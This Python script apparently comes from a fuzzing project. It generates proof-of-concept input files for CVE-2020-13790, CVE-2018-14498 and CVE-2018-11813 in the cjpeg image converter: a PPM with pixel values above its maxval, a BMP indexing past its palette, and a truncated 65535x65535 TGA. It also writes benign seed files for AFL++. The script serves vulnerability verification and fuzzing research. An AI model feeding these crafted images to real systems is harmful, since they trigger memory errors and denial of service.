#!/usr/bin/env python3
"""
Deterministically generate minimal CLI PoCs (for baseline verification),
non-crashing near-PoC seeds (for AFL++ seeded fuzzing), and the benign
low-maxval PPM seed missing from ImageMagick defaults.
"""
import argparse
import struct
from pathlib import Path


def make_8bit_bmp(width: int, height: int, clr_used: int, pixels: bytes) -> bytes:
    bf_off_bits = 14 + 40 + (clr_used * 4)
    row_stride = (width + 3) & ~3
    padded_pixels = pixels.ljust(row_stride * height, b"\x00")
    file_size = bf_off_bits + len(padded_pixels)

    file_hdr = struct.pack("<2sIHHI", b"BM", file_size, 0, 0, bf_off_bits)
    info_hdr = struct.pack(
        "<IiiHHIIiiII",
        40,          # biSize
        width,
        height,
        1,           # biPlanes
        8,           # biBitCount
        0,           # biCompression (BI_RGB)
        len(padded_pixels),
        0, 0,
        clr_used,
        0,
    )
    # Grayscale palette entries (B, G, R, 0)
    colormap = b"".join(struct.pack("<BBBB", i % 256, i % 256, i % 256, 0) for i in range(clr_used))
    return file_hdr + info_hdr + colormap + padded_pixels


def make_tga(width: int, height: int, pixels: bytes, top_down: bool = True) -> bytes:
    descriptor = 0x20 if top_down else 0x00
    hdr = struct.pack(
        "<BBBHHBHHHHBB",
        0,           # ID length
        0,           # Color map type
        2,           # Image type: uncompressed true-color RGB
        0, 0, 0,     # Color map spec
        0, 0,        # X/Y origin
        width,
        height,
        24,          # Bits per pixel
        descriptor,
    )
    return hdr + pixels


def main():
    ap = argparse.ArgumentParser(description="Generate CLI PoCs and near-PoC seeds.")
    ap.add_argument("--root", default=".", help="Repository root path")
    args = ap.parse_args()

    root = Path(args.root)
    cjpeg_dir = root / "seeds" / "cjpeg"
    tga_dir = root / "seeds" / "cjpeg_targa"
    near_dir = root / "seeds" / "near_poc"
    poc_dir = root / "seeds" / "poc_targeted"

    for d in (cjpeg_dir, tga_dir, near_dir, poc_dir):
        d.mkdir(parents=True, exist_ok=True)

    # 1. Benign low-maxval (15) binary PPM so unguided cjpeg enters rescale[] path
    ppm_valid = b"P6\n2 2\n15\n" + (b"\x0f" * 12)
    (cjpeg_dir / "seed_ppm_lowmaxval.ppm").write_bytes(ppm_valid)
    (near_dir / "near_cve_2020_13790.ppm").write_bytes(ppm_valid)

    # 2. CVE-2020-13790 PoC: 2x2 P6 PPM with maxval=15, pixel values=0xFF (> 15)
    ppm_poc = b"P6\n2 2\n15\n" + (b"\xff" * 12)
    (poc_dir / "poc_cve_2020_13790.ppm").write_bytes(ppm_poc)

    # 3. CVE-2018-14498 PoC & near-PoC: 8-bit BMP with biClrUsed=2
    (near_dir / "near_cve_2018_14498.bmp").write_bytes(
        make_8bit_bmp(width=4, height=1, clr_used=2, pixels=b"\x00\x01\x00\x01")
    )
    (poc_dir / "poc_cve_2018_14498.bmp").write_bytes(
        make_8bit_bmp(width=4, height=1, clr_used=2, pixels=b"\xff\xff\xff\xff")
    )

    # 4. CVE-2018-11813 PoC & near-PoC: truncated top-down 65535x65535 TGA (0 pixel bytes)
    (tga_dir / "seed_valid.tga").write_bytes(
        make_tga(width=4, height=4, pixels=b"\x10\x20\x30" * 16, top_down=True)
    )
    (near_dir / "near_cve_2018_11813.tga").write_bytes(
        make_tga(width=4, height=4, pixels=b"\x10\x20\x30" * 16, top_down=True)
    )
    (poc_dir / "poc_cve_2018_11813.tga").write_bytes(
        make_tga(width=65535, height=65535, pixels=b"", top_down=True)
    )

    print("[+] Generated CLI PoCs, near-PoCs, and low-maxval/TGA seeds.")


if __name__ == "__main__":
    main()
